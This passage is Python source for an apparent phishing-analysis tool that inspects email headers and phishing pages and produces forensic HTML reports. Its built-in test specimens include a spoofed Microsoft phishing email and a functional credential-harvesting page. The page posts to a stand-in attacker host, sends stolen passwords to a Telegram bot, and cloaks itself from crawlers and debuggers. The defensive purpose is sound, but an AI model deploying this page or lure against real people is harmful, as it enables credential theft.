                            engine=self.ENGINE_NAME, category="Header Anomaly",
                            title=f"{header_name}: {desc}",
                            description=f"Header '{header_name}' value suggests: {desc}",
                            severity=sev,
                            evidence=f"{header_name}: {val[:120]}",
                            mitre_id="T1566.001" if sev in (Severity.CRITICAL, Severity.HIGH) else "",
                        ))
                        # Extract IPs from X-Originating-IP
                        if header_name == "X-Originating-IP":
                            ips = re.findall(r'(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})', val)
                            for ip in ips:
                                report.iocs.append(IOC("ip", ip, f"From {header_name}"))

        # ── Content-Type analysis ──
        ct_vals = headers.get("Content-Type", headers.get("content-type", []))
        for ct in ct_vals:
            if "multipart/mixed" in ct.lower():
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Header Anomaly",
                    title="Multipart/Mixed Content — May Contain Attachments",
                    description="Email contains mixed content types — could include malicious attachments",
                    severity=Severity.LOW,
                    evidence=ct[:120],
                ))

        # ── Check for high-priority / importance manipulation ──
        priority_headers = ["X-Priority", "X-MSMail-Priority", "Importance"]
        for ph in priority_headers:
            vals = headers.get(ph, [])
            for val in vals:
                if any(kw in val.lower() for kw in ["1", "high", "urgent"]):
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Social Engineering",
                        title=f"High Priority Flag: {ph}",
                        description=f"Email marked as high priority to create urgency",
                        severity=Severity.LOW,
                        evidence=f"{ph}: {val}",
                        mitre_id="T1566.001",
                    ))
                    break

        # ── MIME-Version / unusual encoding ──
        encoding_vals = headers.get("Content-Transfer-Encoding", [])
        for enc in encoding_vals:
            if "base64" in enc.lower():
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Header Anomaly",
                    title="Base64 Content-Transfer-Encoding",
                    description="Email body is base64-encoded — may hide content from email scanners",
                    severity=Severity.LOW,
                    evidence=f"Content-Transfer-Encoding: {enc}",
                ))

        # ── Structure summary ──
        header_summary = {
            "total_headers": sum(len(v) for v in headers.values()),
            "unique_header_names": len(headers),
            "subject": subjects[0][:100] if subjects else "(none)",
            "from": headers.get("From", headers.get("from", ["(none)"]))[0][:100],
            "to": headers.get("To", headers.get("to", ["(none)"]))[0][:100],
            "date": headers.get("Date", headers.get("date", ["(none)"]))[0][:60],
            "message_id": headers.get("Message-ID", headers.get("message-id", ["(none)"]))[0][:100],
        }
        report.email_headers = header_summary


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14H — DEMO EMAIL HEADERS
# ═══════════════════════════════════════════════════════════════════════

DEMO_EMAIL_HEADERS = """Delivered-To: victim@company.com
Received: by 2002:a05:6902:102b:0:0:0:0 with SMTP id x11csp3921844ybt;
        Tue, 14 Jan 2025 08:23:17 -0800 (PST)
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=1e100.net; s=20230601
X-Gm-Message-State: AOJu0Yw8K3mFGz+abc123
X-Received: by 2002:a17:90a:bc83:b0:2e1:abc:def with SMTP id q3-xyz;
        Tue, 14 Jan 2025 08:23:16 -0800 (PST)
ARC-Authentication-Results: i=1; mx.google.com;
       dkim=fail header.i=@microsoft.com header.s=selector2 header.b=abc123;
       spf=softfail (google.com: domain of transitioning noreply@microsoftt-security.tk does not designate 185.234.72.19 as permitted sender) smtp.mailfrom=noreply@microsoftt-security.tk;
       dmarc=fail (p=REJECT sp=REJECT dis=QUARANTINE) header.from=microsoft.com
Return-Path: <noreply@microsoftt-security.tk>
Received: from mail-out.microsoftt-security.tk (dynamic-185-234-72-19.broadband.provider.net [185.234.72.19])
        by mx.google.com with SMTP id abc123;
        Tue, 14 Jan 2025 08:23:15 -0800 (PST)
Received-SPF: softfail (google.com: domain of transitioning noreply@microsoftt-security.tk does not designate 185.234.72.19 as permitted sender) client-ip=185.234.72.19;
Authentication-Results: mx.google.com;
       dkim=fail header.i=@microsoft.com;
       spf=softfail smtp.mailfrom=noreply@microsoftt-security.tk;
       dmarc=fail header.from=microsoft.com
Received: from localhost (localhost [127.0.0.1])
	by mail-out.microsoftt-security.tk (Postfix) with ESMTP id 4YxAbc;
	Tue, 14 Jan 2025 16:23:12 +0000 (UTC)
From: "Microsoft Account Security" <noreply@microsoft.com>
Reply-To: "Microsoft Support" <msft-support-verify@protonmail.com>
To: victim@company.com
Subject: [URGENT] Unusual sign-in activity on your Microsoft account - Action Required
Date: Tue, 14 Jan 2025 16:23:10 +0000
Message-ID: <20250114162310.abc123@microsoftt-security.tk>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="----=_NextPart_000_0001_01DA1234"
X-Mailer: PHPMailer 6.8.1
X-Priority: 1
X-Originating-IP: [185.234.72.19]
Importance: High

Dear Valued Customer,

We have detected unusual sign-in activity on your Microsoft account from an unrecognized device.

Location: Moscow, Russia
IP Address: 91.215.85.42
Time: January 14, 2025 at 3:47 PM UTC

If this was not you, your account may be compromised. Please verify your identity immediately to prevent your account from being suspended within 24 hours.

Click here to verify your account:
https://microsoftt-security.tk/verify?uid=victim@company.com&token=abc123

If you do not take action within 24 hours, your account will be temporarily locked for security purposes.

Thank you,
Microsoft Account Security Team

This is an automated message from Microsoft Corporation, One Microsoft Way, Redmond, WA 98052.
Do not reply directly to this email.

https://bit.ly/3xMs-verify-account

Tracking: https://microsoftt-security.tk/pixel.php?id=8827&u=victim@company.com
"""


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14 — DECOMPILER ORCHESTRATOR (DUAL-MODE)
# ═══════════════════════════════════════════════════════════════════════

class PhishingDecompiler:
    """Orchestrates all analysis engines — dual-mode: phishing pages + email headers."""

    def __init__(self):
        # Phishing page engines (1-8)
        self.page_engines = [
            CredentialHarvestingEngine(),
            ExfiltrationEngine(),
            BrandSpoofingEngine(),
            EvasionEngine(),
            ObfuscationEngine(),
            KitFamilyEngine(),
            IOCExtractor(),
            StructuralAnalyzer(),
        ]
        # Email header engines (9-13)
        self.email_engines = [
            EmailAuthEngine(),
            SenderSpoofingEngine(),
            RoutingAnalysisEngine(),
            EmailPayloadEngine(),
            EmailSocialEngineeringEngine(),
        ]
        self.scorer = RiskScorer()
        self.email_parser = EmailHeaderParser()

    def analyze_file(self, filepath, progress_cb=None, force_mode=None):
        path = Path(filepath)
        content = path.read_text(encoding="utf-8", errors="ignore")
        return self.analyze_content(content, path.name, progress_cb, force_mode)

    def analyze_content(self, content, filename="unknown", progress_cb=None, force_mode=None):
        import time
        start = time.time()

        # Detect mode
        mode = force_mode or detect_input_type(content)

        report = DecompilerReport(
            filename=filename,
            file_size=len(content.encode("utf-8")),
            file_hash_md5=hashlib.md5(content.encode()).hexdigest(),
            file_hash_sha256=hashlib.sha256(content.encode()).hexdigest(),
            generated_at=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            analysis_mode=mode,
            raw_html=content,
        )

        if mode == "email_header":
            self._run_email_analysis(content, report, progress_cb)
        else:
            self._run_page_analysis(content, report, progress_cb)

        # Score
        if progress_cb:
            progress_cb("Calculating risk score...")
        self.scorer.score(report)

        report.analysis_duration_ms = int((time.time() - start) * 1000)

        if progress_cb:
            progress_cb(f"Analysis complete — {len(report.findings)} findings, risk: {report.risk_score:.0f}/100")

        return report

    def _run_page_analysis(self, content, report, progress_cb):
        """Run phishing page analysis engines 1-8."""
        if progress_cb:
            progress_cb("Parsing HTML structure...")
        parser = PhishingHTMLParser()
        try:
            parser.feed(content)
        except Exception:
            pass

        engine_names = [
            "Credential Harvesting", "Exfiltration Analysis",
            "Brand Spoofing Detection", "Evasion Detection",
            "Obfuscation Analysis", "Kit Family Matching",
            "IOC Extraction", "Structural Analysis",
        ]
        for i, engine in enumerate(self.page_engines):
            name = engine_names[i] if i < len(engine_names) else type(engine).__name__
            if progress_cb:
                progress_cb(f"Engine {i+1}/8: {name}...")
            try:
                engine.analyze(parser, content, report)
            except Exception as e:
                report.findings.append(Finding(
                    engine=name, category="Error",
                    title=f"Engine Error: {name}",
                    description=str(e),
                    severity=Severity.INFO,
                ))

    def _run_email_analysis(self, content, report, progress_cb):
        """Run email header analysis engines 9-13, then IOC extraction and cross-referencing."""
        if progress_cb:
            progress_cb("Parsing email headers...")
        headers, body = self.email_parser.parse(content)

        engine_names = [
            "Authentication (SPF/DKIM/DMARC)", "Sender Spoofing Detection",
            "Routing / Received Chain", "Payload URL Analysis",
            "Social Engineering & Header Anomalies",
        ]
        for i, engine in enumerate(self.email_engines):
            name = engine_names[i] if i < len(engine_names) else type(engine).__name__
            if progress_cb:
                progress_cb(f"Engine {i+1}/5: {name}...")
            try:
                engine.analyze(headers, body, content, report)
            except Exception as e:
                report.findings.append(Finding(
                    engine=name, category="Error",
                    title=f"Engine Error: {name}",
                    description=str(e),
                    severity=Severity.INFO,
                ))

        # Run IOC extractor on the raw email too
        if progress_cb:
            progress_cb("Extracting IOCs from email...")
        try:
            # Create a minimal parser with empty results for IOC extraction
            dummy_parser = PhishingHTMLParser()
            IOCExtractor().analyze(dummy_parser, content, report)
        except Exception:
            pass

        # If body contains HTML, run brand spoofing and kit family on it
        if body and re.search(r'<html|<body|<form|<input', body, re.I):
            if progress_cb:
                progress_cb("Analyzing embedded HTML body...")
            try:
                html_parser = PhishingHTMLParser()
                html_parser.feed(body)
                BrandSpoofingEngine().analyze(html_parser, body, report)
                KitFamilyEngine().analyze(html_parser, body, report)
            except Exception:
                pass


# ═══════════════════════════════════════════════════════════════════════
# SECTION 15 — DEMO PHISHING HTML (built-in test specimen)
# ═══════════════════════════════════════════════════════════════════════

DEMO_PHISHING_HTML = r"""<!DOCTYPE html>
<html>
<head>
    <title>Sign in to your Microsoft Account</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <link rel="icon" href="https://logincdn.msftauth.net/shared/1.0/content/images/favicon_a_eupayfgghqiai7k9sol6lg2.ico">
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #f2f2f2; margin: 0; }
        .outer { max-width: 440px; margin: 80px auto; background: #fff; padding: 44px;
                 box-shadow: 0 2px 6px rgba(0,0,0,.2); }
        .logo { width: 108px; margin-bottom: 16px; }
        h1 { font-size: 24px; font-weight: 600; margin: 16px 0; color: #1b1b1b; }
        input[type=email], input[type=password], input[type=text] {
            width: 100%; padding: 8px 10px; margin: 8px 0; border: 1px solid #666;
            font-size: 15px; box-sizing: border-box; }
        input[type=submit] { background: #0067b8; color: white; border: none;
            padding: 10px 20px; font-size: 15px; cursor: pointer; margin-top: 16px; }
        .small { font-size: 13px; color: #666; margin-top: 12px; }
        .small a { color: #0067b8; text-decoration: none; }
        /* user-select: none for anti-forensic */
        .outer { user-select: none; }
    </style>
</head>
<body oncontextmenu="return false" onselectstart="return false">
<div class="outer">
    <img class="logo" src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSIxMDgiIGhlaWdodD0iMjQiPjxyZWN0IHdpZHRoPSIyNCIgaGVpZ2h0PSIyNCIgZmlsbD0iI2YyNTAyMiIvPjxyZWN0IHg9IjI4IiB3aWR0aD0iMjQiIGhlaWdodD0iMjQiIGZpbGw9IiM3ZmJhMDAiLz48cmVjdCB5PSIyOCIgd2lkdGg9IjI0IiBoZWlnaHQ9IjI0IiBmaWxsPSIjMDBhNGVmIi8+PHJlY3QgeD0iMjgiIHk9IjI4IiB3aWR0aD0iMjQiIGhlaWdodD0iMjQiIGZpbGw9IiNmZmI5MDAiLz48L3N2Zz4=" alt="Microsoft">
    <h1>Sign in</h1>
    <div id="step-1">
        <form id="loginForm" action="https://evil-phish.tk/collect.php" method="POST">
            <input type="hidden" name="victim_token" value="TRK-8872-XJ">
            <input type="hidden" name="campaign_id" value="MS365-2024-Q4">
            <input type="email" name="loginfmt" placeholder="Email, phone, or Skype" autocomplete="off">
            <input type="password" name="passwd" placeholder="Password" style="display:none" id="pwdField">
            <input type="text" name="otpcode" placeholder="Enter your verification code" style="display:none" id="otpField">
            <input type="submit" value="Next" id="nextBtn">
        </form>
    </div>
    <div class="small">
        <a href="#">Can't access your account?</a><br>
        <a href="#">Sign in with a security key</a>
    </div>
    <div class="small" style="margin-top:24px">
        No account? <a href="#">Create one!</a>
    </div>
</div>

<script>
// ==== BOT DETECTION ====
(function(){
    if(navigator.webdriver || window.__phantom || window.callPhantom){
        document.body.innerHTML = '<h1>404 Not Found</h1>';
        return;
    }
    // Check for headless chrome
    if(!window.chrome || !window.chrome.runtime){
        // suspicious but continue
    }
    // Canvas fingerprint
    var c = document.createElement('canvas');
    var ctx = c.getContext('2d');
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillText('fingerprint', 2, 2);
    var fp = c.toDataURL();
})();

// ==== USER-AGENT FILTERING ====
var ua = navigator.userAgent.toLowerCase();
if(/googlebot|bingbot|yahoo|crawler|spider|slurp|baidu|yandex/.test(ua)){
    window.location = 'https://www.microsoft.com';
}

// ==== GEOFENCING CHECK ====
fetch('https://ipapi.co/json/').then(r=>r.json()).then(d=>{
    var blocked = ['RU','CN','KP'];
    if(blocked.indexOf(d.country_code) !== -1){
        document.body.innerHTML = '<h1>Access Denied</h1>';
    }
});

// ==== ANTI-DEBUG ====
setInterval(function(){
    debugger;
}, 100);

// ==== MULTI-STEP HARVESTING ====
var step = 1;
document.getElementById('nextBtn').addEventListener('click', function(e){
    if(step === 1){
        e.preventDefault();
        document.getElementById('pwdField').style.display = 'block';
        step = 2;
    } else if(step === 2){
        e.preventDefault();
        document.getElementById('otpField').style.display = 'block';
        document.getElementById('nextBtn').value = 'Verify';
        step = 3;
    }
    // step 3 = real submit
});

// ==== TELEGRAM EXFIL (secondary channel) ====
function exfil(data){
    var botToken = '6847291053:AAH_kZ7mNvR3xPq8BwEjLs1dFy2KcU9oX4w';
    var chatId = '-1001892456789';
    var msg = '🎣 New victim!\nEmail: ' + data.email + '\nPass: ' + data.pass;
    var url = 'https://api.telegram.org/bot' + botToken + '/sendMessage';
    fetch(url, {
        method: 'POST',
        headers: {'Content-Type':'application/json'},
        body: JSON.stringify({chat_id: chatId, text: msg, parse_mode:'HTML'})
    });
}

// ==== INTERCEPT FORM SUBMIT ====
document.getElementById('loginForm').addEventListener('submit', function(e){
    var email = document.querySelector('[name=loginfmt]').value;
    var pass = document.querySelector('[name=passwd]').value;
    exfil({email: email, pass: pass});
});

// ==== ENCODED REDIRECT (post-phish) ====
var _0x4f2a = ["\x68\x74\x74\x70\x73\x3A\x2F\x2F\x6C\x6F\x67\x69\x6E\x2E\x6D\x69\x63\x72\x6F\x73\x6F\x66\x74\x2E\x63\x6F\x6D"];
// decodes to: https://login.microsoft.com
</script>

<!-- Tracking pixel -->
<img src="https://evil-phish.tk/pixel.php?c=MS365-2024-Q4" width="1" height="1" style="display:none">
<iframe src="https://evil-phish.tk/fingerprint.html" width="0" height="0" style="display:none;border:0"></iframe>
</body>
</html>"""


# ═══════════════════════════════════════════════════════════════════════
# SECTION 16 — HTML REPORT GENERATOR
# ═══════════════════════════════════════════════════════════════════════

def _h(text):
    """HTML-escape helper."""
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")

def generate_html_report(r: DecompilerReport) -> str:
    """Generate a professional forensic HTML report."""

    sev_counts = Counter(f.severity.value for f in r.findings)

    # Build findings rows
    findings_rows = ""
    for i, f in enumerate(sorted(r.findings, key=lambda x: list(Severity).index(x.severity))):
        color = SEVERITY_COLOR.get(f.severity, "#768390")
        findings_rows += f"""
        <tr>
            <td><span class="sev-badge" style="background:{color}">{f.severity.value}</span></td>
            <td><strong>{_h(f.title)}</strong><br><span class="dim">{_h(f.description)}</span></td>
            <td class="mono">{_h(f.engine)}</td>
            <td class="mono">{_h(f.mitre_id)}</td>
            <td class="mono dim" style="max-width:300px;word-break:break-all">{_h(f.evidence[:200])}</td>
        </tr>"""

    # Brand section
    brand_html = ""
    if r.brand_matches:
        brand_cards = ""
        for bm in r.brand_matches:
            brand_cards += f"""
            <div class="brand-card">
                <div class="brand-name">{_h(bm.brand)}</div>
                <div class="brand-conf">{bm.confidence:.0f}% confidence</div>
                <div class="brand-ind">{'<br>'.join(_h(i) for i in bm.indicators[:6])}</div>
            </div>"""
        brand_html = f'<div class="section"><div class="sec-title">🎭 Brand Spoofing Detected</div><div class="brand-grid">{brand_cards}</div></div>'

    # Kit family section
    kit_html = ""
    if r.kit_matches:
        kit_cards = ""
        for km in r.kit_matches:
            kit_cards += f"""
            <div class="kit-card">
                <div class="kit-name">{_h(km.family)} <span class="kit-conf">({km.confidence:.0f}%)</span></div>
                <div class="kit-desc">{_h(km.description)}</div>
            </div>"""
        kit_html = f'<div class="section"><div class="sec-title">🧬 Kit Family Matches</div>{kit_cards}</div>'

    # IOC section
    ioc_html = ""
    if r.iocs:
        ioc_by_type = defaultdict(list)
        for ioc in r.iocs:
            ioc_by_type[ioc.ioc_type].append(ioc)
        ioc_tables = ""
        for itype, iocs in sorted(ioc_by_type.items()):
            rows = "".join(f"<tr><td class='mono'>{_h(ioc.value)}</td><td class='dim'>{_h(ioc.context)}</td></tr>" for ioc in iocs[:20])
            ioc_tables += f"""
            <div class="ioc-group">
                <h4>{_h(itype.upper().replace('_', ' '))} ({len(iocs)})</h4>
                <table class="ioc-table"><tbody>{rows}</tbody></table>
            </div>"""
        ioc_html = f'<div class="section"><div class="sec-title">🔍 Indicators of Compromise ({len(r.iocs)} total)</div>{ioc_tables}</div>'

    # Decoded strings
    decoded_html = ""
    if r.decoded_strings:
        items = "".join(f"<li class='mono'>{_h(d[:150])}</li>" for d in r.decoded_strings[:15])
        decoded_html = f'<div class="section"><div class="sec-title">🔓 Decoded / Deobfuscated Strings</div><ul>{items}</ul></div>'

    # Email-specific sections
    email_details_html = ""
    email_auth_html = ""
    email_sender_html = ""
    email_routing_html = ""
    email_urls_html = ""

    if r.analysis_mode == "email_header":
        # Email details
        if r.email_headers:
            rows = "".join(f"<tr><td><strong>{_h(k.replace('_', ' ').title())}</strong></td><td class='mono'>{_h(str(v))}</td></tr>"
                           for k, v in r.email_headers.items())
            email_details_html = f'<div class="section"><div class="sec-title">📧 Email Details</div><table><tbody>{rows}</tbody></table></div>'

        # Authentication
        if r.email_auth:
            auth_cards = ""
            for proto in ("spf", "dkim", "dmarc"):
                info = r.email_auth.get(proto, {})
                result = info.get("result", "not found")
                color = "#3fb950" if result == "pass" else "#DA3633" if result in ("fail", "softfail") else "#F0B429"
                auth_cards += f'<div class="sum-card"><div class="sum-val" style="color:{color}">{_h(result.upper())}</div><div class="sum-lbl">{proto.upper()}</div></div>'
            email_auth_html = f'<div class="section"><div class="sec-title">🔑 Email Authentication</div><div class="sum-grid" style="grid-template-columns:repeat(3,1fr)">{auth_cards}</div></div>'

        # Sender analysis
        sa = r.email_sender_analysis
        if sa and sa.get("from_email"):
            mismatches_html = ""
            if sa.get("mismatches"):
                mismatches_html = '<div style="margin-top:12px">' + ''.join(
                    f'<span class="chip" style="border-color:#DA3633;color:#DA3633">{_h(m)}</span>' for m in sa["mismatches"]
                ) + '</div>'
            email_sender_html = f'''<div class="section"><div class="sec-title">⚠ Sender Analysis</div>
                <table><tbody>
                <tr><td><strong>From</strong></td><td class="mono">{_h(sa.get("from_email", ""))}</td></tr>
                <tr><td><strong>Display Name</strong></td><td class="mono">{_h(sa.get("from_display", ""))}</td></tr>
                <tr><td><strong>Return-Path</strong></td><td class="mono">{_h(sa.get("return_path", ""))}</td></tr>
                <tr><td><strong>Reply-To</strong></td><td class="mono">{_h(sa.get("reply_to", ""))}</td></tr>
                </tbody></table>{mismatches_html}</div>'''

        # Routing hops
        if r.email_hops:
            hop_rows = ""
            for hop in r.email_hops:
                tls_icon = "🔒" if hop.get("tls") else "⚠ Plain"
                hop_rows += f'''<tr>
                    <td>{hop.get("index", 0)}</td>
                    <td class="mono">{_h(hop.get("from_host", "?"))}</td>
                    <td class="mono">{_h(hop.get("by_host", "?"))}</td>
                    <td>{_h(hop.get("protocol", ""))}</td>
                    <td>{tls_icon}</td>
                    <td class="dim mono" style="font-size:11px">{_h(', '.join(hop.get('ips', [])))}</td></tr>'''
            email_routing_html = f'''<div class="section"><div class="sec-title">🔗 Routing Chain ({len(r.email_hops)} hops)</div>
                <table><thead><tr><th>#</th><th>From</th><th>By</th><th>Protocol</th><th>TLS</th><th>IPs</th></tr></thead>
                <tbody>{hop_rows}</tbody></table></div>'''

        # Body URLs
        if r.email_urls:
            url_rows = "".join(f'<tr><td class="mono" style="word-break:break-all">{_h(u)}</td></tr>' for u in r.email_urls)
            email_urls_html = f'<div class="section"><div class="sec-title">🔗 URLs in Email Body ({len(r.email_urls)})</div><table><tbody>{url_rows}</tbody></table></div>'

    # Summary chips
    def _chips(items, color):
        if not items: return ""
        return " ".join(f'<span class="chip" style="border-color:{color};color:{color}">{_h(i)}</span>' for i in items)

    cred_chips = _chips(r.credential_types, "#DA3633")
    exfil_chips = _chips(r.exfil_endpoints[:8], "#F47067")
    evas_chips = _chips(r.evasion_techniques, "#F0B429")
    obfu_chips = _chips(r.obfuscation_methods, "#6CB4EE")

    # Risk color
    risk_color = "#DA3633" if r.risk_score >= 80 else "#F47067" if r.risk_score >= 60 else "#F0B429" if r.risk_score >= 40 else "#6CB4EE" if r.risk_score >= 20 else "#768390"

    mode_label = "EMAIL HEADER ANALYSIS" if r.analysis_mode == "email_header" else "PHISHING PAGE ANALYSIS"

    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Phishing Kit Analysis — {_h(r.filename)}</title>
<style>
:root {{
    --bg: #0d1117; --card: #161b22; --border: #30363d; --text: #e6edf3;
    --dim: #768390; --red: #DA3633; --red2: #F47067; --yellow: #F0B429;
    --blue: #6CB4EE; --green: #3fb950; --mono: 'Cascadia Code', 'Fira Code', 'JetBrains Mono', monospace;
}}
* {{ box-sizing: border-box; margin: 0; padding: 0; }}
body {{ background: var(--bg); color: var(--text); font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Helvetica, Arial, sans-serif; line-height: 1.6; }}
.container {{ max-width: 1100px; margin: 0 auto; padding: 32px 24px; }}
.header {{ text-align: center; padding: 40px 0 30px; border-bottom: 1px solid var(--border); margin-bottom: 30px; }}
.header h1 {{ font-size: 28px; font-weight: 700; letter-spacing: -0.5px; }}
.header .subtitle {{ color: var(--dim); font-size: 14px; margin-top: 6px; }}

.risk-banner {{ background: var(--card); border: 2px solid {risk_color}; border-radius: 12px;
    padding: 28px 32px; margin-bottom: 28px; display: flex; align-items: center; gap: 28px; flex-wrap: wrap; }}
.risk-score {{ font-size: 56px; font-weight: 800; color: {risk_color}; line-height: 1; }}
.risk-label {{ font-size: 22px; font-weight: 700; color: {risk_color}; }}
.risk-meta {{ color: var(--dim); font-size: 13px; margin-top: 4px; }}

.hazard-line {{ height: 4px; background: repeating-linear-gradient(90deg, {risk_color} 0, {risk_color} 20px, var(--bg) 20px, var(--bg) 40px);
    margin: 20px 0; border-radius: 2px; }}

.file-bar {{ background: var(--card); border: 1px solid var(--border); border-radius: 8px;
    padding: 16px 20px; margin-bottom: 24px; display: grid; grid-template-columns: 1fr 1fr; gap: 8px;
    font-size: 13px; }}
.file-bar code {{ color: var(--blue); font-family: var(--mono); font-size: 12px; }}

.sum-grid {{ display: grid; grid-template-columns: repeat(5, 1fr); gap: 12px; margin-bottom: 28px; }}
.sum-card {{ background: var(--card); border: 1px solid var(--border); border-radius: 8px; padding: 16px; text-align: center; }}
.sum-val {{ font-size: 32px; font-weight: 800; }}
.sum-lbl {{ color: var(--dim); font-size: 12px; text-transform: uppercase; margin-top: 4px; letter-spacing: 1px; }}

.section {{ background: var(--card); border: 1px solid var(--border); border-radius: 10px; padding: 24px; margin-bottom: 20px; }}
.sec-title {{ font-size: 17px; font-weight: 700; margin-bottom: 16px; padding-bottom: 10px; border-bottom: 1px solid var(--border); }}

.chip {{ display: inline-block; border: 1px solid; border-radius: 20px; padding: 4px 12px;
    font-size: 12px; font-family: var(--mono); margin: 3px 4px 3px 0; }}

table {{ width: 100%; border-collapse: collapse; font-size: 13px; }}
th {{ text-align: left; padding: 10px 12px; background: rgba(255,255,255,0.03); border-bottom: 1px solid var(--border);
    color: var(--dim); font-weight: 600; font-size: 11px; text-transform: uppercase; letter-spacing: 0.5px; }}
td {{ padding: 10px 12px; border-bottom: 1px solid var(--border); vertical-align: top; }}
tr:hover {{ background: rgba(255,255,255,0.02); }}

.sev-badge {{ display: inline-block; padding: 2px 10px; border-radius: 12px; color: #fff;
    font-size: 11px; font-weight: 700; letter-spacing: 0.5px; }}
.mono {{ font-family: var(--mono); font-size: 12px; }}
.dim {{ color: var(--dim); }}

.brand-grid {{ display: grid; grid-template-columns: repeat(auto-fill, minmax(260px, 1fr)); gap: 12px; }}
.brand-card {{ background: rgba(255,255,255,0.03); border: 1px solid var(--border); border-radius: 8px; padding: 16px; }}
.brand-name {{ font-size: 18px; font-weight: 700; }}
.brand-conf {{ color: var(--yellow); font-size: 13px; margin: 4px 0 8px; }}
.brand-ind {{ color: var(--dim); font-size: 12px; font-family: var(--mono); line-height: 1.6; }}

.kit-card {{ background: rgba(255,255,255,0.03); border: 1px solid var(--border); border-radius: 8px; padding: 16px; margin-bottom: 10px; }}
.kit-name {{ font-size: 16px; font-weight: 700; }}
.kit-conf {{ color: var(--yellow); font-size: 13px; }}
.kit-desc {{ color: var(--dim); font-size: 13px; margin-top: 6px; }}

.ioc-group {{ margin-bottom: 16px; }}
.ioc-group h4 {{ color: var(--blue); font-size: 13px; margin-bottom: 8px; }}
.ioc-table {{ font-size: 12px; }}
.ioc-table td {{ padding: 5px 10px; }}

ul {{ padding-left: 20px; }}
li {{ margin-bottom: 6px; font-size: 13px; }}

.footer {{ text-align: center; padding: 32px; color: var(--dim); font-size: 12px; }}
.footer a {{ color: var(--blue); text-decoration: none; }}

@media (max-width: 768px) {{
    .sum-grid {{ grid-template-columns: repeat(3, 1fr); }}
    .risk-banner {{ flex-direction: column; text-align: center; }}
    .file-bar {{ grid-template-columns: 1fr; }}
}}
</style>
</head>
<body>
<div class="container">

<div class="header">
    <h1>⚠ {mode_label} — FORENSIC REPORT</h1>
    <div class="subtitle">NeatLabs™ Phishing Kit Decompiler v{__version__} — Automated Forensic Report</div>
</div>

<div class="risk-banner">
    <div>
        <div class="risk-score">{r.risk_score:.0f}</div>
        <div style="color:var(--dim);font-size:12px;text-align:center">/ 100</div>
    </div>
    <div>
        <div class="risk-label">RISK LEVEL: {r.risk_level}</div>
        <div class="risk-meta">{len(r.findings)} findings across 8 analysis engines &bull; {r.analysis_duration_ms}ms analysis time</div>
    </div>
</div>

<div class="hazard-line"></div>

<div class="file-bar">
    <div><strong>File:</strong> {_h(r.filename)} ({r.file_size:,} bytes)</div>
    <div><strong>Analyzed:</strong> {_h(r.generated_at)}</div>
    <div><strong>MD5:</strong> <code>{r.file_hash_md5}</code></div>
    <div><strong>SHA-256:</strong> <code>{r.file_hash_sha256}</code></div>
</div>

<div class="sum-grid">
    <div class="sum-card"><div class="sum-val" style="color:var(--red)">{sev_counts.get('CRITICAL', 0)}</div><div class="sum-lbl">Critical</div></div>
    <div class="sum-card"><div class="sum-val" style="color:var(--red2)">{sev_counts.get('HIGH', 0)}</div><div class="sum-lbl">High</div></div>
    <div class="sum-card"><div class="sum-val" style="color:var(--yellow)">{sev_counts.get('MEDIUM', 0)}</div><div class="sum-lbl">Medium</div></div>
    <div class="sum-card"><div class="sum-val" style="color:var(--blue)">{sev_counts.get('LOW', 0)}</div><div class="sum-lbl">Low</div></div>
    <div class="sum-card"><div class="sum-val" style="color:var(--dim)">{sev_counts.get('INFO', 0)}</div><div class="sum-lbl">Info</div></div>
</div>

{"<div class='section'><div class='sec-title'>🔐 Credentials Harvested</div>" + cred_chips + "</div>" if cred_chips else ""}
{"<div class='section'><div class='sec-title'>📡 Exfiltration Endpoints</div>" + exfil_chips + "</div>" if exfil_chips else ""}
{"<div class='section'><div class='sec-title'>🛡 Evasion Techniques</div>" + evas_chips + "</div>" if evas_chips else ""}
{"<div class='section'><div class='sec-title'>🎭 Obfuscation Methods</div>" + obfu_chips + "</div>" if obfu_chips else ""}

{brand_html}
{kit_html}

{email_details_html}
{email_auth_html}
{email_sender_html}
{email_routing_html}
{email_urls_html}

<div class="section">
<div class="sec-title">📋 All Findings ({len(r.findings)})</div>
<table>
<thead><tr><th>Severity</th><th>Finding</th><th>Engine</th><th>MITRE</th><th>Evidence</th></tr></thead>
<tbody>{findings_rows}</tbody>
</table>
</div>

{ioc_html}
{decoded_html}

</div>
<div class="footer">
    <p>Generated by <strong>NeatLabs™ Phishing Kit Decompiler</strong> v{__version__}</p>
    <p><a href="https://neatlabs.ai">neatlabs.ai</a> &middot; Stealth Entry LLC &middot; Service-Disabled Veteran-Owned Small Business</p>
    <p style="margin-top:6px">&copy; {datetime.now().year} NeatLabs™</p>
</div>
</body></html>"""


# ═══════════════════════════════════════════════════════════════════════
# SECTION 17 — CLI MODE
# ═══════════════════════════════════════════════════════════════════════

class CLIRunner:
    def run(self, args):
        R = "\033[0m"; B = "\033[1m"; RED = "\033[91m"; YEL = "\033[93m"
        GRN = "\033[92m"; DIM = "\033[90m"; CYN = "\033[96m"

        print(f"\n{YEL}{'═'*60}{R}")
        print(f"  {B}NEATLABS™ PHISHING KIT DECOMPILER v{__version__}{R}")
        print(f"  {DIM}Dual-Mode: Phishing Pages + Email Headers{R}")
        print(f"{YEL}{'═'*60}{R}\n")

        decompiler = PhishingDecompiler()

        if args.demo:
            print(f"  {CYN}▶ Loading phishing page demo specimen...{R}\n")
